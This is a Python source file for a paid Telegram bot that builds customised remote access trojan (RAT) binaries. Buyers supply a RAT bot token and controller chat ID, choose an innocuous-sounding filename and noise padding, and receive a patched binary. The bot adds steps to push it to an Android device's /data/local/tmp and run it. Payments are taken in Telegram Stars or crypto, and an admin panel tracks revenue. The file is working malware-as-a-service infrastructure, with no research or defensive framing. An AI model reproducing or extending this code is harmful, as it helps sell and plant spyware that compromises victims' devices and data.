#!/usr/bin/env python3
# bot.py — Builder Bot v0.6.12 (fixed)
# Fixes:
#   - /tmp permission denied → use ./builds/ directory
#   - callback buttons crash (update.message=None) → use query.message
#   - HTML formatting for messages
#   - error handler added

import logging
import os
import time
from datetime import datetime
from pathlib import Path

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.constants import ParseMode
from telegram.ext import (
    Application, CommandHandler, MessageHandler, CallbackQueryHandler,
    ContextTypes, filters,
)

import config as cfg
import database as db
from builder import build_binary

logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO,
)
logger = logging.getLogger(__name__)

build_sessions = {}

BUILDS_DIR = Path('./builds')
BUILDS_DIR.mkdir(exist_ok=True)


def is_admin(user_id: int) -> bool:
    return user_id in cfg.ADMIN_IDS


async def send_msg(update: Update, text: str, reply_markup=None):
    if update.callback_query:
        try:
            await update.callback_query.edit_message_text(
                text, reply_markup=reply_markup, parse_mode=ParseMode.HTML,
                disable_web_page_preview=True)
        except Exception:
            await update.callback_query.message.reply_text(
                text, reply_markup=reply_markup, parse_mode=ParseMode.HTML,
                disable_web_page_preview=True)
    else:
        await update.message.reply_text(
            text, reply_markup=reply_markup, parse_mode=ParseMode.HTML,
            disable_web_page_preview=True)


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    db.create_or_update_user(user.id, user.username or '', user.first_name or '')
    text = (
        f'Hello, <b>{user.first_name}</b>!\n\n'
        f'This is a <b>Binary Builder Bot</b>\n\n'
        f'<b>Pricing:</b>\n'
        f'  • {cfg.ACCESS_PRICE_STARS} Telegram Stars\n'
        f'  • OR <b>${cfg.ACCESS_PRICE_USD}</b> crypto (USDT/BTC/TON/LTC)\n\n'
        f'<b>Includes:</b>\n'
        f'  • {cfg.BUILDS_PER_PURCHASE} builds\n'
        f'  • {cfg.SUBSCRIPTION_DAYS} days access\n\n'
        f'<b>Extra {cfg.EXTRA_BUILDS_COUNT} builds:</b> ${cfg.EXTRA_BUILDS_PRICE_USD}\n\n'
        f'<b>Commands:</b>\n'
        f'  /buy — purchase access\n'
        f'  /build — generate binary\n'
        f'  /status — check subscription\n'
        f'  /help — full help'
    )
    keyboard = [
        [InlineKeyboardButton('Buy Access', callback_data='buy_menu')],
        [InlineKeyboardButton('Build', callback_data='build_start'),
         InlineKeyboardButton('Status', callback_data='status')],
    ]
    await send_msg(update, text, InlineKeyboardMarkup(keyboard))


async def cmd_buy(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await show_buy_menu(update, context)


async def show_buy_menu(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = (
        '<b>Payment Options</b>\n\n'
        f'<b>1. Telegram Stars:</b> {cfg.ACCESS_PRICE_STARS}\n'
        f'   Send {cfg.ACCESS_PRICE_STARS} Stars to this bot\n'
        f'   Then send screenshot as proof\n\n'
        f'<b>2. Crypto:</b> ${cfg.ACCESS_PRICE_USD}\n'
        f'   Send to one of these wallets:\n\n'
    )
    for coin, addr in cfg.CRYPTO_WALLETS.items():
        text += f'   <b>{coin}:</b>\n   <code>{addr}</code>\n\n'
    text += (
        f'After payment, send screenshot/tx_hash here.\n'
        f'Admin will confirm <b>manually</b>.\n\n'
        f'You get: <b>{cfg.BUILDS_PER_PURCHASE} builds</b> + <b>{cfg.SUBSCRIPTION_DAYS} days</b>\n\n'
        f'<b>Extra {cfg.EXTRA_BUILDS_COUNT} builds:</b> ${cfg.EXTRA_BUILDS_PRICE_USD}'
    )
    keyboard = [
        [InlineKeyboardButton('I paid — send proof', callback_data='paid_proof')],
        [InlineKeyboardButton('Back', callback_data='back_start')],
    ]
    await send_msg(update, text, InlineKeyboardMarkup(keyboard))


async def cmd_build(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    db.create_or_update_user(user.id, user.username or '', user.first_name or '')
    can, reason = db.can_build(user.id)
    if not can:
        await send_msg(update, f'Cannot build: <b>{reason}</b>\n\nUse /buy to get access.')
        return
    text = (
        '<b>Build started!</b>\n\n'
        'Send me your RAT bot token.\n'
        'Format: <code>123456789:ABCdefGhIjKlMnOpQrStUvWxYz</code>\n\n'
        'Get it from @BotFather'
    )
    build_sessions[user.id] = {'step': 'token'}
    await send_msg(update, text)


async def cmd_status(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    u = db.get_user(user.id)
    if not u:
        await send_msg(update, 'Use /start first.')
        return
    now = int(time.time())
    sub_active = u['subscription_until'] > now
    days_left = max(0, (u['subscription_until'] - now) // 86400) if sub_active else 0
    status = 'ACTIVE' if sub_active else 'EXPIRED'
    status_emoji = '✅' if sub_active else '❌'
    text = (
        f'<b>Subscription:</b> {status_emoji} {status}\n'
        f'<b>Days left:</b> {days_left}\n'
        f'<b>Builds remaining:</b> {u["builds_remaining"]}\n'
        f'<b>Total builds:</b> {u["total_builds"]}\n'
    )
    if not sub_active or u['builds_remaining'] <= 0:
        text += '\nUse /buy to renew.'
    await send_msg(update, text)


async def cmd_help(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = (
        '<b>Help</b>\n\n'
        '<b>User commands:</b>\n'
        '  /start — main menu\n'
        '  /buy — purchase access\n'
        '  /build — generate custom binary\n'
        '  /status — check subscription\n'
        '  /help — this message\n\n'
        '<b>How to build:</b>\n'
        '1. /buy — get access (300 Stars or $5 crypto)\n'
        '2. /build — enter your RAT bot token\n'
        '3. Enter admin chat ID\n'
        '4. Enter desired filename\n'
        '5. Enter desired size (KB, 0 = no padding)\n'
        '6. Bot generates and sends the binary\n\n'
        '<b>Pricing:</b>\n'
        f'  Access: {cfg.ACCESS_PRICE_STARS} Stars or ${cfg.ACCESS_PRICE_USD}\n'
        f'  Includes: {cfg.BUILDS_PER_PURCHASE} builds + {cfg.SUBSCRIPTION_DAYS} days\n'
        f'  Extra {cfg.EXTRA_BUILDS_COUNT} builds: ${cfg.EXTRA_BUILDS_PRICE_USD}'
    )
    await send_msg(update, text)


async def handle_build_session(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    text = update.message.text
    if not text or user.id not in build_sessions:
        return False
    session = build_sessions[user.id]
    step = session['step']
    if step == 'token':
        if ':' not in text or len(text) < 20:
            await update.message.reply_text('Invalid token format. Expected: <code>123456789:ABCdef...</code>\nTry again:', parse_mode=ParseMode.HTML)
            return True
        session['token'] = text.strip()
        session['step'] = 'admin_id'
        await update.message.reply_text('Token saved.\n\nNow send admin chat ID (your Telegram user ID).\nGet it from @userinfobot', parse_mode=ParseMode.HTML)
        return True
    if step == 'admin_id':
        admin_id = text.strip()
        if not admin_id.replace(',', '').isdigit():
            await update.message.reply_text('Invalid ID. Must be numbers only.\nTry again:')
            return True
        session['admin_id'] = admin_id
        session['step'] = 'name'
        await update.message.reply_text('Admin ID saved.\n\nNow send desired filename.\nExample: gmsd, system_helper, my_rat\n(no extension, no spaces)')
        return True
    if step == 'name':
        name = text.strip().replace(' ', '_')
        if not name or '/' in name or '.' in name:
            await update.message.reply_text('Invalid name. No dots, no slashes, no spaces.\nTry again:')
            return True
        session['name'] = name
        session['step'] = 'size'
        await update.message.reply_text('Filename saved.\n\nNow send desired file size in KB.\n0 = no padding (original size ~2.6MB)\n5000 = 5MB (padded with noise)\nMax: 50000 (50MB)')
        return True
    if step == 'size':
        try:
            size_kb = int(text.strip())
        except ValueError:
            await update.message.reply_text('Must be a number. Try again:')
            return True
        if size_kb < 0 or size_kb > 50000:
            await update.message.reply_text('Must be 0-50000. Try again:')
            return True
        session['size'] = size_kb * 1024
        session['step'] = 'confirm'
        summary = (
            '<b>Build Summary:</b>\n\n'
            f'<b>Token:</b> <code>{session["token"][:15]}...</code>\n'
            f'<b>Admin ID:</b> {session["admin_id"]}\n'
            f'<b>Filename:</b> {session["name"]}\n'
            f'<b>Size:</b> {size_kb} KB ({"padded" if size_kb > 0 else "original"})\n\n'
            f'Confirm build? (uses 1 build credit)\n\n'
            f'Send /confirm to proceed or /cancel to abort'
        )
        await update.message.reply_text(summary, parse_mode=ParseMode.HTML)
        return True
    return False


async def cmd_confirm_build(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if user.id not in build_sessions or build_sessions[user.id]['step'] != 'confirm':
        await update.message.reply_text('No pending build. Use /build to start.')
        return
    session = build_sessions[user.id]
    can, reason = db.can_build(user.id)
    if not can:
        await update.message.reply_text(f'Cannot build: {reason}')
        del build_sessions[user.id]
        return
    if not os.path.exists(cfg.TEMPLATE_PATH):
        await update.message.reply_text('Template binary not found. Contact admin.')
        del build_sessions[user.id]
        return
    if not db.use_build(user.id):
        await update.message.reply_text('No builds remaining.')
        del build_sessions[user.id]
        return
    await update.message.reply_text('Building... this may take a few seconds.')
    output_name = session['name']
    output_path = str(BUILDS_DIR / output_name)
    try:
        result = build_binary(
            template_path=cfg.TEMPLATE_PATH,
            output_path=output_path,
            token=session['token'],
            admin_ids=session['admin_id'],
            relay=cfg.DEFAULT_RELAY_URL,
            webapp=cfg.DEFAULT_WEBAPP_URL,
            target_size=session['size'],
        )
        db.log_build(
            user_id=user.id,
            username=user.username or '',
            binary_name=output_name,
            binary_size=result['total_size'],
            token=session['token'][:20] + '...',
            admin_id=session['admin_id'],
        )
        with open(output_path, 'rb') as f:
            await update.message.reply_document(
                document=f,
                filename=output_name,
                caption=(
                    f'<b>Build complete!</b>\n\n'
                    f'<b>Size:</b> {result["total_size"]:,} bytes\n'
                    f'<b>Filename:</b> {output_name}\n\n'
                    f'<b>How to use:</b>\n'
                    f'1. Push to device: /data/local/tmp/{output_name}\n'
                    f'2. chmod 755 /data/local/tmp/{output_name}\n'
                    f'3. Run: /data/local/tmp/{output_name}\n\n'
                    f'<b>Build credits remaining:</b> {db.get_user(user.id)["builds_remaining"]}'
                ),
                parse_mode=ParseMode.HTML,
            )
        os.remove(output_path)
    except Exception as e:
        await update.message.reply_text(f'Build failed: {e}')
        logger.error(f'Build failed: {e}', exc_info=True)
    del build_sessions[user.id]


async def cmd_cancel_build(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if user.id in build_sessions:
        del build_sessions[user.id]
    await update.message.reply_text('Build cancelled.')


async def handle_payment_proof(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    db.create_or_update_user(user.id, user.username or '', user.first_name or '')
    payment_id = db.create_payment(
        user_id=user.id,
        username=user.username or '',
        amount=cfg.ACCESS_PRICE_USD,
        currency='USD',
        method='manual',
    )
    for admin_id in cfg.ADMIN_IDS:
        try:
            if update.message.photo:
                await context.bot.send_photo(
                    chat_id=admin_id,
                    photo=update.message.photo[-1].file_id,
                    caption=(
                        f'<b>Payment proof #{payment_id}</b>\n'
                        f'From: @{user.username or "N/A"} ({user.id})\n'
                        f'Name: {user.first_name}\n\n'
                        f'Confirm: /confirm_payment {payment_id}\n'
                        f'Reject: /reject {payment_id} reason'
                    ),
                    parse_mode=ParseMode.HTML,
                )
            elif update.message.document:
                await context.bot.send_document(
                    chat_id=admin_id,
                    document=update.message.document.file_id,
                    caption=(
                        f'<b>Payment proof #{payment_id}</b>\n'
                        f'From: @{user.username or "N/A"} ({user.id})\n\n'
                        f'Confirm: /confirm_payment {payment_id}\n'
                        f'Reject: /reject {payment_id} reason'
                    ),
                    parse_mode=ParseMode.HTML,
                )
            else:
                await context.bot.send_message(
                    chat_id=admin_id,
                    text=(
                        f'<b>Payment proof #{payment_id}</b>\n'
                        f'From: @{user.username or "N/A"} ({user.id})\n'
                        f'Message: {update.message.text[:200]}\n\n'
                        f'Confirm: /confirm_payment {payment_id}\n'
                        f'Reject: /reject {payment_id} reason'
                    ),
                    parse_mode=ParseMode.HTML,
                )
        except Exception as e:
            logger.error(f'Failed to notify admin {admin_id}: {e}')
    await update.message.reply_text(
        f'<b>Payment proof received (#{payment_id}).</b>\n'
        f'Admin will review and confirm manually.\n'
        f'You will be notified when confirmed.',
        parse_mode=ParseMode.HTML)


async def cmd_admin(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        await update.message.reply_text('Admin only.')
        return
    stats = db.get_stats()
    text = (
        '<b>Admin Panel</b>\n\n'
        f'<b>Stats:</b>\n'
        f'  Total users: {stats["total_users"]}\n'
        f'  Active subs: {stats["active_subs"]}\n'
        f'  Total builds: {stats["total_builds"]}\n'
        f'  Confirmed payments: {stats["confirmed_payments"]}\n'
        f'  Pending payments: {stats["pending_payments"]}\n'
        f'  Revenue: ${stats["revenue"]:.2f}\n\n'
        f'<b>Commands:</b>\n'
        f'  /pending — list pending payments\n'
        f'  /confirm_payment <id> — confirm payment\n'
        f'  /reject <id> [reason] — reject payment\n'
        f'  /grant_sub <user_id> <days> — grant subscription\n'
        f'  /grant_builds <user_id> <count> — grant builds\n'
        f'  /ban <user_id> — ban user\n'
        f'  /unban <user_id> — unban user\n'
        f'  /stats — statistics\n'
        f'  /users — list users\n'
        f'  /broadcast <msg> — broadcast message'
    )
    await update.message.reply_text(text, parse_mode=ParseMode.HTML)


async def cmd_pending(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    payments = db.get_pending_payments()
    if not payments:
        await update.message.reply_text('No pending payments.')
        return
    text = '<b>Pending Payments:</b>\n\n'
    for p in payments:
        text += (
            f'<b>#{p["id"]}</b> | @{p["username"] or "N/A"} ({p["user_id"]})\n'
            f'  ${p["amount"]} {p["currency"]} via {p["method"]}\n'
            f'  {datetime.fromtimestamp(p["created_at"]).strftime("%Y-%m-%d %H:%M")}\n'
            f'  <code>/confirm_payment {p["id"]}</code> | <code>/reject {p["id"]}</code>\n\n'
        )
    await update.message.reply_text(text, parse_mode=ParseMode.HTML)


async def cmd_confirm_payment(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    if not context.args:
        await update.message.reply_text('Usage: /confirm_payment <payment_id>')
        return
    try:
        payment_id = int(context.args[0])
    except ValueError:
        await update.message.reply_text('Invalid ID.')
        return
    db.confirm_payment(payment_id, update.effective_user.id, builds=cfg.BUILDS_PER_PURCHASE, days=cfg.SUBSCRIPTION_DAYS)
    import sqlite3
    conn = sqlite3.connect(db.DB_PATH)
    conn.row_factory = sqlite3.Row
    c = conn.cursor()
    c.execute('SELECT * FROM payments WHERE id = ?', (payment_id,))
    row = c.fetchone()
    conn.close()
    if row:
        p = dict(row)
        try:
            await context.bot.send_message(
                chat_id=p['user_id'],
                text=(
                    f'<b>Payment confirmed!</b>\n\n'
                    f'You now have:\n'
                    f'  • {cfg.BUILDS_PER_PURCHASE} builds\n'
                    f'  • {cfg.SUBSCRIPTION_DAYS} days access\n\n'
                    f'Use /build to start.'
                ),
                parse_mode=ParseMode.HTML,
            )
        except Exception:
            pass
    await update.message.reply_text(f'Payment #{payment_id} confirmed. User got {cfg.BUILDS_PER_PURCHASE} builds + {cfg.SUBSCRIPTION_DAYS} days.')


async def cmd_reject_payment(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    if not context.args:
        await update.message.reply_text('Usage: /reject <payment_id> [reason]')
        return
    try:
        payment_id = int(context.args[0])
    except ValueError:
        await update.message.reply_text('Invalid ID.')
        return
    reason = ' '.join(context.args[1:]) if len(context.args) > 1 else 'Not specified'
    db.reject_payment(payment_id, update.effective_user.id, reason)
    import sqlite3
    conn = sqlite3.connect(db.DB_PATH)
    conn.row_factory = sqlite3.Row
    c = conn.cursor()
    c.execute('SELECT user_id FROM payments WHERE id = ?', (payment_id,))
    row = c.fetchone()
    conn.close()
    if row:
        try:
            await context.bot.send_message(chat_id=row['user_id'], text=f'Payment #{payment_id} rejected. Reason: {reason}')
        except Exception:
            pass
    await update.message.reply_text(f'Payment #{payment_id} rejected.')


async def cmd_grant_sub(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    if len(context.args) < 2:
        await update.message.reply_text('Usage: /grant_sub <user_id> <days>')
        return
    try:
        uid = int(context.args[0])
        days = int(context.args[1])
    except ValueError:
        await update.message.reply_text('Invalid args.')
        return
    db.create_or_update_user(uid)
    new_until = db.grant_subscription(uid, days)
    try:
        await context.bot.send_message(chat_id=uid, text=f'Subscription granted! {days} days added.\nUse /status to check.')
    except Exception:
        pass
    await update.message.reply_text(f'Granted {days} days to {uid}. Until: {datetime.fromtimestamp(new_until).strftime("%Y-%m-%d %H:%M")}')


async def cmd_grant_builds(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    if len(context.args) < 2:
        await update.message.reply_text('Usage: /grant_builds <user_id> <count>')
        return
    try:
        uid = int(context.args[0])
        count = int(context.args[1])
    except ValueError:
        await update.message.reply_text('Invalid args.')
        return
    db.create_or_update_user(uid)
    db.grant_builds(uid, count)
    try:
        await context.bot.send_message(chat_id=uid, text=f'{count} builds granted! Use /build to start.')
    except Exception:
        pass
    await update.message.reply_text(f'Granted {count} builds to {uid}.')


async def cmd_ban(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    if not context.args:
        await update.message.reply_text('Usage: /ban <user_id>')
        return
    try:
        uid = int(context.args[0])
    except ValueError:
        await update.message.reply_text('Invalid ID.')
        return
    db.ban_user(uid, update.effective_user.id)
    await update.message.reply_text(f'User {uid} banned.')


async def cmd_unban(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    if not context.args:
        await update.message.reply_text('Usage: /unban <user_id>')
        return
    try:
        uid = int(context.args[0])
    except ValueError:
        await update.message.reply_text('Invalid ID.')
        return
    db.unban_user(uid, update.effective_user.id)
    await update.message.reply_text(f'User {uid} unbanned.')


async def cmd_stats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    stats = db.get_stats()
    text = (
        f'<b>Statistics:</b>\n\n'
        f'Total users: {stats["total_users"]}\n'
        f'Active subs: {stats["active_subs"]}\n'
        f'Total builds: {stats["total_builds"]}\n'
        f'Confirmed payments: {stats["confirmed_payments"]}\n'
        f'Pending payments: {stats["pending_payments"]}\n'
        f'Revenue: ${stats["revenue"]:.2f}'
    )
    await update.message.reply_text(text, parse_mode=ParseMode.HTML)


async def cmd_users(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    users = db.get_all_users()
    if not users:
        await update.message.reply_text('No users.')
        return
    now = int(time.time())
    text = f'<b>Users ({len(users)}):</b>\n\n'
    for u in users[:50]:
        active = 'ACTIVE' if u['subscription_until'] > now else 'expired'
        banned = ' [BANNED]' if u['is_banned'] else ''
        text += (
            f'<b>{u["user_id"]}</b> @{u["username"] or "N/A"}\n'
            f'  {active} | builds: {u["builds_remaining"]} | total: {u["total_builds"]}{banned}\n'
        )
    await update.message.reply_text(text, parse_mode=ParseMode.HTML)


async def cmd_broadcast(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    if not context.args:
        await update.message.reply_text('Usage: /broadcast <message>')
        return
    msg = ' '.join(context.args)
    users = db.get_all_users()
    sent = 0
    for u in users:
        try:
            await context.bot.send_message(chat_id=u['user_id'], text=f'Broadcast:\n\n{msg}')
            sent += 1
        except Exception:
            pass
    await update.message.reply_text(f'Broadcast sent to {sent}/{len(users)} users.')


async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    data = query.data
    if data == 'buy_menu':
        await show_buy_menu(update, context)
    elif data == 'paid_proof':
        try:
            await query.edit_message_text('Send your payment proof here (screenshot or tx_hash).\nAdmin will review and confirm manually.')
        except Exception:
            await query.message.reply_text('Send your payment proof here (screenshot or tx_hash).\nAdmin will review and confirm manually.')
    elif data == 'build_start':
        await cmd_build(update, context)
    elif data == 'status':
        await cmd_status(update, context)
    elif data == 'back_start':
        await cmd_start(update, context)


async def message_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not user:
        return
    db.create_or_update_user(user.id, user.username or '', user.first_name or '')
    if await handle_build_session(update, context):
        return
    if update.message.photo or update.message.document:
        await handle_payment_proof(update, context)
        return
    await update.message.reply_text('Use /start to begin or /help for commands.')


async def error_handler(update: object, context: ContextTypes.DEFAULT_TYPE):
    logger.error('Exception:', exc_info=context.error)
    if update and hasattr(update, 'effective_chat'):
        try:
            await context.bot.send_message(chat_id=update.effective_chat.id, text='An error occurred. Please try again.')
        except Exception:
            pass


def main():
    db.init_db()
    if not os.path.exists(cfg.TEMPLATE_PATH):
        logger.warning(f'Template not found: {cfg.TEMPLATE_PATH}')
    app = Application.builder().token(cfg.BUILDER_BOT_TOKEN).build()
    app.add_handler(CommandHandler('start', cmd_start))
    app.add_handler(CommandHandler('buy', cmd_buy))
    app.add_handler(CommandHandler('build', cmd_build))
    app.add_handler(CommandHandler('status', cmd_status))
    app.add_handler(CommandHandler('help', cmd_help))
    app.add_handler(CommandHandler('confirm', cmd_confirm_build))
    app.add_handler(CommandHandler('cancel', cmd_cancel_build))
    app.add_handler(CommandHandler('admin', cmd_admin))
    app.add_handler(CommandHandler('pending', cmd_pending))
    app.add_handler(CommandHandler('confirm_payment', cmd_confirm_payment))
    app.add_handler(CommandHandler('reject_payment', cmd_reject_payment))
    app.add_handler(CommandHandler('reject', cmd_reject_payment))
    app.add_handler(CommandHandler('grant_sub', cmd_grant_sub))
    app.add_handler(CommandHandler('grant_builds', cmd_grant_builds))
    app.add_handler(CommandHandler('ban', cmd_ban))
    app.add_handler(CommandHandler('unban', cmd_unban))
    app.add_handler(CommandHandler('stats', cmd_stats))
    app.add_handler(CommandHandler('users', cmd_users))
    app.add_handler(CommandHandler('broadcast', cmd_broadcast))
    app.add_handler(CallbackQueryHandler(button_callback))
    app.add_handler(MessageHandler(filters.TEXT | filters.PHOTO | filters.Document.ALL, message_handler))
    app.add_error_handler(error_handler)
    logger.info('Builder bot started.')
    app.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == '__main__':
    main()
